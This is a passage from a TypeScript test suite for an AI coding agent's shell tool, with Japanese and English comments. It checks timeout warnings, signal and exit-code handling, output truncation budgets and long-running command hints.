              result: new Promise((resolve) => {
                resolveExecutionPromise = resolve;
              }),
            };
          },
        );
        const { promise } = await startArmed('slow-spawn');

        await vi.advanceTimersByTimeAsync(0);
        expect(updateOutputMock).toHaveBeenCalledOnce();
        expect(updateOutputMock).toHaveBeenLastCalledWith(
          expect.stringContaining('about to time out'),
        );

        await settle(promise, { output: 'done' });
      });

      // 【補足】非対話モード（ヘッドレス）や昇格コールバック未接続時は Ctrl+B 警告を出さないことを確認。
      it('should not show the Ctrl+B warning outside interactive mode', async () => {
        (mockConfig.isInteractive as Mock).mockReturnValue(false);
        const promise = startPromotable('headless-build', vi.fn(), () => true);
        await Promise.resolve();

        await vi.advanceTimersByTimeAsync(5_000);
        expect(updateOutputMock).not.toHaveBeenCalled();

        await settle(promise, { output: 'done' });
      });

      it('should not show the Ctrl+B warning when no promote callback is wired', async () => {
        const promise = start('direct-core-build', { timeout: 20_000 });
        await Promise.resolve();

        await vi.advanceTimersByTimeAsync(5_000);
        expect(updateOutputMock).not.toHaveBeenCalled();

        await settle(promise, { output: 'done' });
      });

      // 【補足】早く完了したら警告タイマーがキャンセルされることを確認。
      it('should cancel the near-timeout warning when the command completes early', async () => {
        const promise = startPromotable('quick-cmd', vi.fn(), () => true);
        await Promise.resolve();

        await vi.advanceTimersByTimeAsync(1_000);
        await settle(promise, { output: 'done' });

        await vi.advanceTimersByTimeAsync(10_000);
        expect(updateOutputMock).not.toHaveBeenCalled();
      });

      // 【補足】シェルのハンドルが準備できる前に中断された場合、昇格コントローラの受け渡しも警告タイマーも行わないことを確認。
      it('should not arm the near-timeout warning after an abort that happens before the shell handle is ready', async () => {
        const ac = new AbortController();
        const setPromoteAbortController = vi.fn();
        let resolveShellHandle: (handle: {
          pid: number;
          result: Promise<ShellExecutionResult>;
        }) => void;
        mockShellExecutionService.mockImplementationOnce(
          (_cmd, _cwd, callback) => {
            mockShellOutputCallback = callback;
            return new Promise((resolve) => {
              resolveShellHandle = resolve;
            });
          },
        );
        const promise = startPromotable(
          'slow-spawn',
          setPromoteAbortController,
          () => true,
          ac.signal,
        );

        ac.abort();
        resolveShellHandle!({
          pid: 12345,
          result: new Promise((resolve) => {
            resolveExecutionPromise = resolve;
          }),
        });
        await Promise.resolve();
        await Promise.resolve();
        expect(setPromoteAbortController).not.toHaveBeenCalled();

        await vi.advanceTimersByTimeAsync(5_000);
        expect(updateOutputMock).not.toHaveBeenCalled();

        await settle(promise, {
          output: 'partial',
          exitCode: null,
          signal: 15,
          aborted: true,
        });
      });

      it('should clean up a pending trailing flush if execute() rejects', async () => {
        //
        // 日本語
        // サービスは resolve 前に例外を投げることがある（例: PTY の動的 import 失敗）。エラーはそのまま伝播し、
        // 遅れて更新を発火するタイマーは残らない（ハンドル取得前にはチャンクも警告も発生し得ない）。
        // The service can throw before resolving (e.g. PTY dynamic import
        // failure): the error propagates and no timer survives to fire a late
        // update (no chunk or near-timeout warning can precede the handle).
        const ac = new AbortController();
        mockShellExecutionService.mockImplementationOnce(() => {
          throw new Error('pty-import-failed');
        });

        await expect(
          build('pty-cmd', { timeout: 20_000 }).execute(
            ac.signal,
            updateOutputMock,
          ),
        ).rejects.toThrow('pty-import-failed');

        // 日本語: その後に中断しても、クラッシュも更新もしてはならない（リスナーのリークがないこと）。
        // Aborting afterwards must not crash or update (no listener leak).
        ac.abort();
        await vi.advanceTimersByTimeAsync(5_000);
        expect(updateOutputMock).not.toHaveBeenCalled();
      });

      // 【補足】ANSI（PTY）のチャンクは画面の状態そのものなので、間引かずに即時転送することを確認。
      it('should pass ANSI chunks through immediately without throttling', async () => {
        const promise = start('interactive-cmd');

        // 日本語: 両方の ANSI チャンクとも、続けざまに即時に updateOutput を発火する。
        // Both ANSI chunks fire updateOutput immediately, back-to-back.
        emit(ansiChunk('Hello'));
        emit(ansiChunk('World'));

        expect(updateOutputMock).toHaveBeenCalledTimes(2);

        await settle(promise);
      });
    });

    // 【補足】code mode（LLM が書いたスクリプトからツールを呼ぶ仕組み）経由の実行では、巨大なコマンド本文を
    // 結果に繰り返し含めない（トークンの無駄を防ぐ）ことを確認。runWithToolCallSource で呼び出し元を設定している。
    it.each([0, 1])(
      'omits repeated command source from nested shell results (exit %i)',
      async (exitCode) => {
        const command = 'echo ' + 'large-script-source'.repeat(3000);
        const invocation = build(command);
        const promise = runWithToolCallSource({ kind: 'code_mode' }, () =>
          invocation.execute(mockAbortSignal),
        );
        resolveShellExecution({
          output: 'diagnostic output',
          exitCode,
          error: null,
        });
        const result = await promise;
        expectText(
          result.llmContent,
          ['diagnostic output', `Exit Code: ${exitCode}`],
          ['large-script-source'],
        );
        expect(String(result.llmContent).length).toBeLessThan(1000);
        if (exitCode !== 0) {
          expectText(
            result.error?.message,
            ['diagnostic output'],
            ['large-script-source'],
          );
        }
      },
    );

    // 【補足】非 0 終了はツールエラー（SHELL_EXECUTE_ERROR）として報告し、出力が空なら代替メッセージを表示することを確認。
    // %j は引数を JSON 形式でタイトルに埋め込む記法。
    it.each(['failed output', ''])(
      'reports a foreground non-zero exit with output %j as a tool error',
      async (output) => {
        const result = await runFg('failing-command', { output, exitCode: 3 });

        expect(shellResultText(result.returnDisplay)).toBe(
          output || 'Command exited with code: 3',
        );
        expect(result.error).toEqual({
          message: expect.stringContaining('Exit Code: 3'),
          type: ToolErrorType.SHELL_EXECUTE_ERROR,
        });
        expect(result.error?.message).toContain(
          output || 'Output (stdout and stderr combined): (empty)',
        );
        expect(result.returnDisplay).toMatchObject({
          type: 'shell_result',
          version: 1,
          outcome: 'failed',
          output,
          exitCode: 3,
        });
      },
    );

    /** A foreground run killed by SIGTERM (numeric code 15), not by us. （自分たちではなく SIGTERM（数値コード 15）で殺されたフォアグラウンド実行。） */
    const SIGTERMED = { output: '', exitCode: null, signal: 15 };
    /** The tool error a signal-terminated foreground run reports. （シグナル終了したフォアグラウンド実行が報告するツールエラー。） */
    const SIGNAL_15_ERROR = {
      message: expect.stringContaining('Signal: 15'),
      type: ToolErrorType.SHELL_EXECUTE_ERROR,
    };

    // 【補足】ここから: シグナルによる終了の扱い。外部から殺された場合はエラー、ユーザーキャンセルはエラーにしない。
    // PTY では正常終了でも signal 0 が付くことがあるので、0 はシグナル終了とみなさない。
    it('reports a foreground signal termination as a tool error', async () => {
      const result = await runFg('signal-terminated-command', SIGTERMED);

      expect(result.error).toEqual(SIGNAL_15_ERROR);
      expect(shellResultText(result.returnDisplay)).toBe(
        'Command terminated by signal: 15',
      );
    });

    it('keeps a successful PTY exit code successful with signal 0 metadata', async () => {
      const result = await runFg('pty-cleanup-command', {
        output: 'completed',
        exitCode: 0,
        signal: 0,
      });

      expect(result.error).toBeUndefined();
      expect(result.llmContent).toContain(
        'Output (stdout and stderr combined): completed',
      );
      expect(result.returnDisplay).toEqual({
        type: 'shell_result',
        version: 1,
        text: 'completed',
        output: 'completed',
        directory: '/test/dir',
        exitCode: 0,
        signal: 0,
        pid: 12345,
        error: null,
        outcome: 'completed',
        notices: [],
        truncated: false,
        outputFiles: [],
      });
    });

    it('reports a PTY signal termination as a tool error', async () => {
      const result = await runFg('pty-signal-terminated-command', {
        output: '',
        exitCode: 0,
        signal: 15,
      });

      expect(result.error).toEqual(SIGNAL_15_ERROR);
    });

    it('does not report a user-cancelled signal as a tool error', async () => {
      const result = await runFg('cancelled-command', {
        ...SIGTERMED,
        aborted: true,
      });

      expect(result.error).toBeUndefined();
      expect(result.llmContent).toContain('Command was cancelled');
      expect(result.returnDisplay).toMatchObject({
        outcome: 'cancelled',
        output: '',
        signal: 15,
      });
    });

    // 【補足】grep / diff / test などは「見つからない・違う」を exit 1 で表す（エラーではない）ため、
    // exit 1 をツールエラーにしないことを確認（LLM が失敗と誤解しないように）。
    it.each([
      'grep pattern file',
      'rg pattern file',
      'diff before after',
      'test -f missing',
      '[ -f missing ]',
      '[[ -f missing ]]',
      '"C:\\\\tools\\\\grep.exe" pattern file',
    ])('does not report exit 1 from %s as a tool error', async (command) => {
      const result = await runFg(command, {
        output: 'negative result',
        exitCode: 1,
      });

      expect(result.error).toBeUndefined();
      expect(result.llmContent).toContain('Exit Code: 1');
      expect(result.returnDisplay).toMatchObject({
        outcome: 'completed',
        exitCode: 1,
        error: null,
      });
    });

    it('does not report exit 1 from a pipeline ending in grep as a tool error', async () => {
      const result = await runFg('ps aux | grep missing-process', {
        output: '',
        exitCode: 1,
      });

      expect(result.error).toBeUndefined();
      expect(result.llmContent).toContain('Exit Code: 1');
    });

    // 【補足】上記の例外は限定的であることを確認: find の exit 1、複合コマンドの exit 1、許可リストのコマンドでも exit 2 はエラー。
    it.each([
      [
        'reports exit 1 from find as a tool error',
        'find missing-directory',
        'find: missing-directory: No such file or directory',
        1,
      ],
      [
        'does not exempt exit 1 from a mixed compound command',
        'false && ps aux | grep pattern',
        '',
        1,
      ],
      [
        'reports exit 2 from an allowlisted command as a tool error',
        'grep pattern file',
        'grep failed',
        2,
      ],
    ])('%s', async (_title, command, output, exitCode) => {
      const result = await runFg(command, { output, exitCode });

      expect(result.error?.type).toBe(ToolErrorType.SHELL_EXECUTE_ERROR);
    });

    // 【補足】出力切り詰め（truncation）の閾値に関するテスト。Shell ツールの既定の上限は 30,000 文字で、
    // 超えた分は truncateToolOutput（./truncation.ts）が全文をファイルに保存し、先頭/末尾のプレビューだけを LLM に返す。
    // LLM のコンテキストウィンドウ（トークン）を大量の出力で埋め尽くさないための仕組み。
    // recordReminderReserve は、後から追記する record_artifact の案内文の分を予算から差し引いておくための予約量。
    describe('output truncation threshold', () => {
      const TRUNCATED = 'Tool output was too large and has been truncated';
      const ADVISORY = 'this foreground command ran for 60s';
      const recordReminderReserve = 2 + SHELL_RECORD_ARTIFACT_REMINDER.length;

      /** Runs `mid-output-cmd` to `output`/`exitCode` after 60s of faked Date/performance (so the advisory appends). （偽の Date/performance で 60 秒経過させてから `mid-output-cmd` を `output`/`exitCode` で終わらせる（長時間実行の助言が追記される）。） */
      const runPastAdvisory = (output: string, exitCode = 0) => {
        fakeTimers({ toFake: ['Date', 'performance'] });
        return runFg(
          'mid-output-cmd',
          { output, exitCode },
          { advanceMs: 60_000 },
        );
      };

      // 【補足】maxOutputChars はスケジューラが参照する出力上限。未設定なら 30k、明示設定ならその値になることを確認。
      it('keeps the 30k Shell default when no threshold is configured', () => {
        expect(shellTool.maxOutputChars).toBe(30_000);
      });

      it.each([25_000, 10_000, 100_000, Number.POSITIVE_INFINITY])(
        'exposes the explicit threshold %s to the scheduler',
        (threshold) => {
          setExplicitThreshold(threshold);

          expect(shellTool.maxOutputChars).toBe(threshold);
        },
      );

      // 【補足】truncateToolOutput に渡す閾値が、30k から追記分の予約量を引いた値になることを確認。
      it('passes the 30k Shell default to output truncation', async () => {
        const spy = await spyTruncation();

        await runFg('large-output-cmd', { output: 'x'.repeat(35_000) });

        expect(spy).toHaveBeenCalledWith(
          mockConfig,
          ShellTool.Name,
          expect.any(String),
          expect.objectContaining({
            threshold: 30_000 - recordReminderReserve,
          }),
        );
      });

      // 【補足】閾値を 100k に明示した場合、40k の出力は切り詰められずそのまま LLM に渡ることを確認。
      it('keeps 40k model-facing output when the explicit threshold is 100k', async () => {
        setExplicitThreshold(100_000);
        const output = 'x'.repeat(40_000);
        const result = await runFg('large-output-cmd', { output, exitCode: 0 });

        expectText(result.llmContent, [output], [TRUNCATED]);
        expect(result.persistedOutputFiles).toBeUndefined();
      });

      // 【補足】生出力キャプチャ（ShellRawCaptureSink）が渡された場合、ここでは切り詰め・ファイル保存を行わず
      // （プレビューを全文として保存しない）、キャプチャ側に結果を渡すことを確認。
      it('does not persist a raw capture preview as full output', async () => {
        const truncationModule = await import('./truncation.js');
        const spy = vi
          .spyOn(truncationModule, 'truncateToolOutput')
          .mockResolvedValue({
            content: 'Full output saved to /tmp/preview.output; use read_file.',
            outputFile: '/tmp/preview.output',
          });
        const capture: ShellRawCaptureSink = {
          write: vi.fn().mockResolvedValue(undefined),
          finish: vi.fn().mockResolvedValue(undefined),
          setStarted: vi.fn(),
          setProcessResult: vi.fn(),
        };
        const output = 'x'.repeat(64 * 1024);
        try {
          const invocation = shellTool.build({
            command: 'large-output-cmd',
            is_background: false,
          }) as ShellToolInvocation;
          const pending = invocation.execute(
            mockAbortSignal,
            undefined,
            undefined,
            undefined,
            undefined,
            undefined,
            capture,
          );
          resolveShellExecution({ output, exitCode: 0 });
          const result = await pending;

          expect(spy).not.toHaveBeenCalled();
          expect(result.llmContent).toContain(output);
          expect(result.llmContent).not.toContain('/tmp/preview.output');
          expect(result.llmContent).not.toContain('read_file');
          expect(result.persistedOutputFiles).toBeUndefined();
          expect(result.returnDisplay).toMatchObject({ outputFiles: [] });
          expect(mockShellExecutionService.mock.calls[0][5]).toMatchObject({
            maxBufferedOutputBytes: 64 * 1024,
          });
          expect(capture.setProcessResult).toHaveBeenCalledWith(
            expect.objectContaining({ output, exitCode: 0 }),
          );
        } finally {
          spy.mockRestore();
        }
      });

      // 【補足】低い閾値を明示した場合、その値（から予約量を引いたもの）で切り詰め、保存ファイルを persistedOutputFiles と表示に載せることを確認。
      it('passes an explicit low threshold to output truncation', async () => {
        setExplicitThreshold(10_000);
        const outputFile = '/tmp/qwen-temp/shell-output.txt';
        const truncatedContent =
          'Tool output was too large and has been truncated.';
        const spy = await spyTruncation({
          content: truncatedContent,
          outputFile,
        });

        const result = await runFg('large-output-cmd', {
          output: 'x'.repeat(15_000),
        });

        expect(spy).toHaveBeenCalledWith(
          mockConfig,
          ShellTool.Name,
          expect.any(String),
          expect.objectContaining({
            threshold: 10_000 - recordReminderReserve,
            previewChars: 4000,
            lines: Number.POSITIVE_INFINITY,
          }),
        );
        expect(result.llmContent).toContain(truncatedContent);
        expect(result.persistedOutputFiles).toEqual([outputFile]);
        expect(result.returnDisplay).toMatchObject({
          outputFiles: [outputFile],
        });
      });

      // 【補足】閾値が 4k 未満なら、プレビュー文字数も閾値以下に制限されることを確認。
      it('limits the preview budget to an explicit threshold below 4k', async () => {
        setExplicitThreshold(1000);
        const spy = await spyTruncation();

        await runFg('large-output-cmd', { output: 'x'.repeat(5000) });

        expect(spy).toHaveBeenCalledWith(
          mockConfig,
          ShellTool.Name,
          expect.any(String),
          expect.objectContaining({
            threshold: 1000 - recordReminderReserve,
            previewChars: 1000 - recordReminderReserve,
          }),
        );
      });

      // 【補足】outputBudgetApplied は「このツールが自分で出力サイズを予算内に収めた」という印。
      // スケジューラはこの印があると、汎用の二重切り詰めを行わない。
      describe('outputBudgetApplied', () => {
        //
        // 日本語
        // スケジューラの汎用の退避（spill）関門は、「全体」の閾値（既定 25k）+ 余裕 3k ≈ 28k にあり、Shell の 30k 予算より低い。
        // この範囲の出力は、何も切っていなくても印が必要。そうしないと関門が先頭だけに再制限し、プレビューが短い先頭部分に潰れてしまう。
        // The scheduler's generic spill gate sits at the GLOBAL threshold (25k
        // default) + 3k headroom ≈ 28k, below Shell's 30k budget. Output in
        // that window needs the marker even when nothing was cut, or the gate
        // re-bounds it head-only and the preview collapses to a short head.
        it('marks a body that fits the threshold, leaving it untouched', async () => {
          const output = 'x'.repeat(29_000);
          const result = await runFg('mid-output-cmd', { output, exitCode: 0 });

          expect(result.outputBudgetApplied).toBe(true);
          expect(result.llmContent).toContain(output);
          expect(result.persistedOutputFiles).toBeUndefined();
        });

        it('marks a body that exceeded the threshold', async () => {
          const result = await runFg('large-output-cmd', {
            output: 'x'.repeat(35_000),
            exitCode: 0,
          });

          expect(result.outputBudgetApplied).toBe(true);
        });

        //
        // 日本語
        // スケジューラが自身のエラー関門をスキップするのは、`error.message` が印付きの本文とバイト単位で同一な場合だけ。
        // したがってこの同一性は重要な前提である。
        // The scheduler skips its error gate only when `error.message` is still
        // byte-for-byte the marked body, so this identity is load-bearing.
        it('marks a non-zero exit and reports the same text as error.message', async () => {
          const result = await runFg('failing-cmd', {
            output: 'y'.repeat(29_000),
            exitCode: 1,
          });

          expect(result.outputBudgetApplied).toBe(true);
          expect(result.error?.message).toBe(result.llmContent);
        });

        it('leaves an explicit background launch unmarked', async () => {
          const result = await runBg('sleep 100');

          //
          // 日本語
          // まず受付メッセージを検証する: `toBeUndefined` だけだと、この経路に到達しなかった結果でも通ってしまう。
          // Assert the receipt first: `toBeUndefined` alone would also pass
          // for a result that never reached this path.
          expect(result.llmContent).toContain('Background shell started.');
          expect(result.outputBudgetApplied).toBeUndefined();
        });

        it('marks a timed-out foreground body carrying the partial output', async () => {
          //
          // 日本語
          // スケジューラのタイムアウト分岐は、印付きの本文には関門を適用しない。したがって約 29k のタイムアウト時の本文が
          // そのままモデルに届くかどうかは、印だけで決まる。
          // The scheduler's timeout branch stands its gate down for a marked
          // body, so the marker alone decides whether a ~29k timed-out body
          // reaches the model whole.
          const partial = 'x'.repeat(29_000);
          stubAbortSignal(timedOutSignal());

          const result = await runFg(
            'long-running-command',
            { output: partial, exitCode: null, aborted: true },
            { timeout: 5000 },
          );

          expect(result.error?.type).toBe(ToolErrorType.EXECUTION_TIMEOUT);
          expect(result.outputBudgetApplied).toBe(true);
          expect(result.llmContent).toContain(partial);
          //
          // 日本語
          // タイムアウトの error.message は意図的に短い要約だけにしているので、この経路で上限を示すのは印だけ。
          // The timeout error.message is deliberately the short summary alone,
          // so the marker is the only bound signal on this path.
          expect(result.error?.message).not.toBe(result.llmContent);
        });

        it('reserves the appended advisory out of the body budget', async () => {
          //
          // 日本語
          // 長時間実行の助言はツール内でのサイズ調整の「後」に追記されるので、本文の予算から差し引く必要がある。
          // そうしないと、ツールごとの処理が組み立て後の文字列を別の方針で再制限してしまう。約 100 文字のヘッダーにより、
          // 29_700 は（予算 − 助言, 予算］の帯に入り、予算超過として扱われる。
          // The long-run advisory is appended AFTER in-tool sizing, so it comes
          // out of the body budget; otherwise the per-tool pass re-bounds the
          // assembled string under a second policy. The ~100-char header puts
          // 29_700 in the (budget - advisory, budget] band sized as over-budget.
          const output = 'x'.repeat(29_700);
          const result = await runPastAdvisory(output);

          expect(result.outputBudgetApplied).toBe(true);
          //
          // 日本語
          // 予約がなければ本文はそのまま収まり、助言の追記で組み立て後の文字列が予算を超えてしまう。
          // Without the reservation the body would fit whole and the advisory
          // would push the assembled string past the budget.
          expectText(result.llmContent, [ADVISORY], [output]);
          expect(String(result.llmContent).length).toBeLessThanOrEqual(30_000);
        });

        it('reserves the appended attribution warning out of the body budget', async () => {
          //
          // 日本語
          // 帰属の警告は、もう一方の追記部分。単独では 30k に収まるが警告込みでは収まらないコミット本文は、
          // 予算超過として扱わなければならない。そうしないと組み立て後の文字列が、印が保証する量を超える。
          // 約 121 文字のヘッダーにより 29,850 はその帯に入る。
          // The attribution warning is the other appended half: a commit body
          // that fits 30k alone but not with the warning must be sized as
          // over-budget, or the assembled string exceeds what the marker
          // vouches for. The ~121-char header puts 29,850 in that band.
          const longMessage = `notes exploded: ${'x'.repeat(300)}`;
          const output = 'x'.repeat(29_850);
          const result = await commitWithNoteFailure(longMessage, output);

          expect(result.outputBudgetApplied).toBe(true);
          expect(result.llmContent).toContain(
            `AI attribution note skipped: ${longMessage.slice(0, 120)}.`,
          );
          //
          // 日本語
          // 予算超過として扱われた: 生の出力は消え、切り詰めの目印があり、本文 + 警告が宣言した予算内に収まっている。
          // Sized as over-budget: raw output gone, sentinel present, and body +
          // warning still fits the declared budget.
          expect(String(result.llmContent)).not.toContain(output);
          expect(result.llmContent).toContain(TRUNCATED);
          expect(String(result.llmContent).length).toBeLessThanOrEqual(30_000);
        });

        it('still delivers a band-fitting body whole with the advisory', async () => {
          //
          // 日本語
          // 縮めすぎの防止: 予算 − 助言を十分に下回る本文は、助言込みで丸ごと届けられる。
          // Guards against over-shrinking: a body comfortably under
          // budget-minus-advisory is delivered whole, advisory included.
          const output = 'x'.repeat(29_000 - recordReminderReserve);
          const result = await runPastAdvisory(output);

          expect(result.outputBudgetApplied).toBe(true);
          expectText(result.llmContent, [output, ADVISORY], [TRUNCATED]);
          expect(String(result.llmContent).length).toBeLessThanOrEqual(30_000);
        });

        it('keeps a sub-advisory explicit threshold from disarming the pass it marks', async () => {
          //
          // 日本語
          // 退行防止: 予約は助言のサイズを明示閾値から差し引くが、その閾値は助言より小さいことがある（スキーマに最小値がない）。
          // `threshold <= 0` では truncateToolOutput は本文をそのまま返すのに、無条件の印がそれを保証してしまい、
          // スケジューラの失敗経路の関門が解除される。下限の補正（clamp）で処理が働き続けるようにする。
          // Regression: the reservation subtracts the advisory size from an
          // explicit threshold that can be below it (no schema minimum); at
          // `threshold <= 0` truncateToolOutput returns the body untouched while
          // the unconditional marker still vouches for it, standing the
          // scheduler's failure-path gate down. The clamp keeps the pass running.
          setExplicitThreshold(100);
          const output = 'x'.repeat(5_000);
          // 日本語: 60 秒を過ぎているので、約 619 文字の予約が 100 文字の閾値を超える。
          // Past 60s, so the ~619-char reservation exceeds the 100-char threshold.
          const result = await runPastAdvisory(output, 3);

          //
          // 日本語
          // 失敗時は error.message が llmContent そのものなので、本文中の切り詰め目印がモデルに見える唯一の上限表示。
          // On failure error.message IS llmContent, so the sentinel on the body
          // is the only bound the model sees.
          expect(result.error?.type).toBe(ToolErrorType.SHELL_EXECUTE_ERROR);
          expect(result.error?.message).toBe(result.llmContent);
          expect(result.outputBudgetApplied).toBe(true);
          expect(result.llmContent).toContain(TRUNCATED);
          expect(String(result.llmContent)).not.toContain(output);
          expect(result.persistedOutputFiles?.length).toBeGreaterThan(0);
        });

        it('keeps the exit-code line when the reservation would eat a sub-advisory threshold', async () => {
          //
          // 日本語
          // 対になる固定テスト: 明示的な 600 文字の閾値では、約 620 文字の予約によりプレビューが 1 文字になり、
          // 出力行も末尾の `Exit Code:` 行も残らない。予約を閾値の半分までに抑えることで、末尾のプレビューに終了コード行が残る。
          // Companion pin: at an explicit 600-char threshold the ~620-char
          // reservation would leave a 1-char preview keeping neither the rows
          // nor the trailing `Exit Code:` line. Capping the reservation at half
          // the threshold keeps the exit-code line in the tail preview.
          setExplicitThreshold(600);
          const output = 'x'.repeat(5_000);
          const result = await runPastAdvisory(output, 3);

          expect(result.outputBudgetApplied).toBe(true);
          expectText(result.llmContent, [ADVISORY, TRUNCATED]);
          expect(String(result.llmContent)).not.toContain(output);
          expect(result.llmContent).toContain('Exit Code: 3');
        });
      });
    });

    // 【補足】フック（hooks）向けの表示（returnDisplay）には全文を残し、LLM 向けにはプレビューへ圧縮することを確認。
    it('preserves full successful display for hooks before preview compaction', async () => {
      const output =
        'A'.repeat(20_000) + '\nHOOK_MIDDLE_SENTINEL\n' + 'B'.repeat(20_000);
      const result = await runFg('printf large-output', {
        output,
        exitCode: 0,
      });

      expect(result.error).toBeUndefined();
      expect(shellResultText(result.returnDisplay)).toContain(output);
      expect(result.returnDisplay).toMatchObject({
        output,
        truncated: false,
      });
      expect(result.outputBudgetApplied).toBe(true);
      expect(result.persistedOutputFiles?.length).toBeGreaterThan(0);
      expect(result.llmContent).not.toContain('HOOK_MIDDLE_SENTINEL');
    });

    // 【補足】切り詰めたが全文ファイルを保存できなかった場合、persistedOutputFiles は空配列（保存しなかったという判断）になることを確認。
    it('retains shell truncation without an artifact and records the persistence decision', async () => {
      const originalOutput = 'A'.repeat(30_001);
      const shortenedContent =
        'Tool output was too large and has been truncated.\n[mocked truncated body]\n[Note: Could not save full output to file]';
      await spyTruncation({ content: shortenedContent });

      const result = await runFg('large-output-cmd', {
        output: originalOutput,
      });

      expectText(result.llmContent, [shortenedContent], [originalOutput]);
      expect(result.persistedOutputFiles).toEqual([]);
    });

    // 【補足】長時間かかったフォアグラウンドコマンドの結果に「次回は is_background: true を検討して」という
    // 助言（hint）を付ける機能のテスト。LLM が開発サーバー等をフォアグラウンドで起動し続けるのを防ぐ狙い。
    describe('long-running foreground hint', () => {
      //
      // 日本語
      // 自動バックグラウンド化の助言は effectiveTimeout / 2 で出る（以下では既定の 120 秒に対する 60_000ms を前提とする）。
      // 成功時「と」エラー時に発火し、ユーザーキャンセル・タイムアウト・外部シグナルでは（それぞれ独自のメッセージがあるので）
      // 抑制され、バックグラウンド経路では決して発火しない。shell.ts は単調増加の `performance.now()` で時間を測るので
      // `performance` を偽物にする（そうしないと `advanceTimersByTimeAsync` 下ではほぼ 0 になる）。`Date` を偽物にするのは、
      // ストリーミング間引きの `lastUpdateTime` など Date を使う箇所を決定的にするため。
      // Auto-bg advisory at effectiveTimeout / 2 (60_000ms for the default
      // 120s, assumed below): fires on success AND error, is suppressed on
      // user-cancel / timeout / external signal (own messaging), never fires
      // on the background path. `performance` is faked because shell.ts times
      // with monotonic `performance.now()` (near zero under
      // `advanceTimersByTimeAsync` otherwise); `Date` keeps the streaming
      // throttle's `lastUpdateTime` and other Date callers deterministic.
      beforeEach(() => {
        vi.useFakeTimers({ toFake: ['Date', 'performance'] });
      });
      afterEach(() => {
        vi.useRealTimers();
      });

      const HINT = 'foreground command ran for';

      /** runFg that advances `advanceMs` of fake time before settling. （`advanceMs` 分の偽の時間を進めてから決着させる runFg。） */
      /** runFg after `advanceMs` of fake time; a string `result` is a clean exit's output. （`advanceMs` の偽の時間経過後の runFg。`result` が文字列なら正常終了時の出力とみなす。） */
      const runFor = (
        advanceMs: number,
        command: string,
        result: string | Partial<ShellExecutionResult>,
        params: Partial<ShellToolParams> = {},
      ) =>
        runFg(
          command,
          typeof result === 'string' ? { output: result } : result,
          { advanceMs, ...params },
        );

      /** Asserts the 60s advisory reached both the model and the user's display. （60 秒の助言がモデルとユーザー表示の両方に届いたことを検証する。） */
      const expectHintShown = (result: ToolResult) => {
        expect(result.returnDisplay).toMatchObject({
          type: 'shell_result',
          version: 1,
          outcome: 'completed',
          notices: [expect.stringContaining(`${HINT} 60s`)],
        });
        expect(result.llmContent).toContain(`${HINT} 60s`);
      };

      // 【補足】60 秒以上かかったら助言が付き、is_background: true と /tasks（バックグラウンドタスク一覧コマンド）が案内されることを確認。
      it('appends the long-run hint when a foreground command runs ≥ 60s', async () => {
        const result = await runFor(60_000, 'pytest -q', 'all green');
        expectText(result.llmContent, [
          'this foreground command ran for 60s',
          'is_background: true',
          '/tasks',
        ]);
      });

      it('appends the hint when a successful foreground command with empty output runs ≥ 60s', async () => {
        //
        // 日本語
        // 書き込みだけのコマンド（`tar czf`, `cp -r`, `dd`）はよく無言で exit 0 するので、非デバッグの `returnDisplayMessage` は '' になる。
        // 助言が TUI に出る唯一の行であり、60 秒待ったユーザーにもそれが見えるべき。
        // Write-only commands (`tar czf`, `cp -r`, `dd`) often exit 0 silently,
        // leaving the non-debug `returnDisplayMessage` '': the hint is the only
        // TUI line, and the user who waited 60s should see it too.
        const result = await runFor(65_000, 'write-to-disk.sh', '');
        expect(result.llmContent).toContain(`${HINT} 65s`);
        expect(shellResultText(result.returnDisplay)).toContain(`${HINT} 65s`);
      });

      it('omits the hint when a foreground command finishes under threshold', async () => {
        const result = await runFor(5_000, 'echo hi', 'hi');
        expectText(result.llmContent, [], [HINT, 'is_background: true']);
      });

      it('appends the hint when a long-running foreground command exits non-zero', async () => {
        //
        // 日本語
        // 「実行されたが失敗した」: `error` は spawn や準備段階の失敗用に予約されている（shellExecutionService.ts 参照）ので、
        // exit N では `error: null` のまま。失敗で 60 秒以上ブロックされたなら、「次回はバックグラウンドで」は依然当てはまる。
        // "Ran but failed": `error` is reserved for spawn/setup failures (see
        // shellExecutionService.ts), so exit N leaves `error: null`. Blocked
        // >60s on a failure, "background it next time" still applies.
        const result = await runFor(75_000, 'flaky.sh', {
          output: '',
          exitCode: 1,
          error: null,
        });
        expectText(result.llmContent, [
          'Exit Code: 1',
          'this foreground command ran for 75s',
        ]);
      });

      it('omits the hint on aborted commands (timeout / user-cancel paths surface their own messaging)', async () => {
        //
        // 日本語
        // `sleep N` ではなく `tail -f` を使うのは、sleep の検証で build 時に拒否されないようにするため。
        // `tail -f`, not `sleep N`, so the sleep validator doesn't reject it at
        // build time.
        const result = await runFor(120_000, 'tail -f /tmp/never.log', {
          output: '',
          exitCode: null,
          aborted: true,
        });
        expectText(result.llmContent, ['Command was cancelled'], [HINT]);
      });

      it('omits the hint on the timeout path (combinedSignal aborted, signal not)', async () => {
        //
        // 日本語
        // 上の `aborted: true` はユーザーキャンセルの分岐。タイムアウトの分岐（`combinedSignal.aborted && !signal.aborted`）には
        // 中断済みの合成シグナルが必要。抑制の判定（`!result.aborted` → `!combinedSignal.aborted`）を入れ替える変更が
        // はっきり失敗するよう固定している。
        // `aborted: true` above is the user-cancel branch. The TIMEOUT branch
        // (`combinedSignal.aborted && !signal.aborted`) needs an aborted
        // combined signal, pinned so flipping the suppression check
        // (`!result.aborted` → `!combinedSignal.aborted`) fails loudly.
        const userAbort = new AbortController();
        stubAbortSignal(fakeSignal(false), timedOutSignal());

        const promise = build('tail -f /tmp/never.log', {
          timeout: 60_000,
        }).execute(userAbort.signal);
        await vi.advanceTimersByTimeAsync(60_000);
        resolveShellExecution({
          output: 'partial',
          exitCode: null,
          aborted: true,
        });
        const result = await promise;

        expect(result.llmContent).toContain('Command timed out after 60000ms');
        expect(result.error?.type).toBe(ToolErrorType.EXECUTION_TIMEOUT);
        expect(result.llmContent).not.toContain(HINT);
      });

      it('omits the hint when the process was killed by an external signal (SIGTERM / OOM / etc.)', async () => {
        //
        // 日本語
        // `aborted` は自分たちの AbortSignal が発火したときだけ立つ。したがってコンテナ停止、k8s の退避（eviction）、OOM killer、
        // プロセスグループを回収する別プロセスなどによる SIGTERM は中断扱いではない。プロセスは完了していないので、
        // 「次回はバックグラウンドで」は当てはまらない。（数値のシグナルコード: SIGTERM = 15。）
        // `aborted` is set only when our AbortSignal fired, so SIGTERM from
        // container shutdown, k8s eviction, the OOM killer or a sibling reaping
        // the group is non-aborted; the process didn't finish, so "background
